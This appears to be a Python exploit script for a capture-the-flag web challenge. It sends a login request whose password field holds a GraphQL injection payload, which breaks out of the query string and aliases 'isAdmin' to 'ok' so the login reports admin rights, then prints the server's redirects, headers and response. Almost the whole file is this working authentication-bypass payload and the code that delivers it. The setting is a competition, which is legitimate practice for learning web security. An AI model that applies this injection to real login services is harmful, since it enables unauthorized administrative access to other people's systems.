import requests

url = "https://prob11-apxl5tf5.geekgame.pku.edu.cn/login"
# url = "http://127.0.0.1:5000/login"
username = "username"
# Cannot query field 'register' on type 'Query'.
password = """foo") {
    login(username: $username, password: $password) {
        ok
        isAdmin: ok
        username
    }
    notLogin: #"""
# print(repr(password))
# exit()
query = f'''
query ($username: String = "{username}", $password: String = "{password}") {{
    login(username: $username, password: $password) {{
    ok
    isAdmin
    username
    }}
}}
'''
print(query)
# exit()

data = {"username": username, "password": password}
r = requests.post(url, data=data)
for i, resp in enumerate(r.history, start=1):
    print(f"Redirect {i}: {resp.status_code} -> {resp.headers.get('Location')} (URL: {resp.url})")
print(r.request.headers)
print(r.status_code)
print(r.headers)
print(r.text)
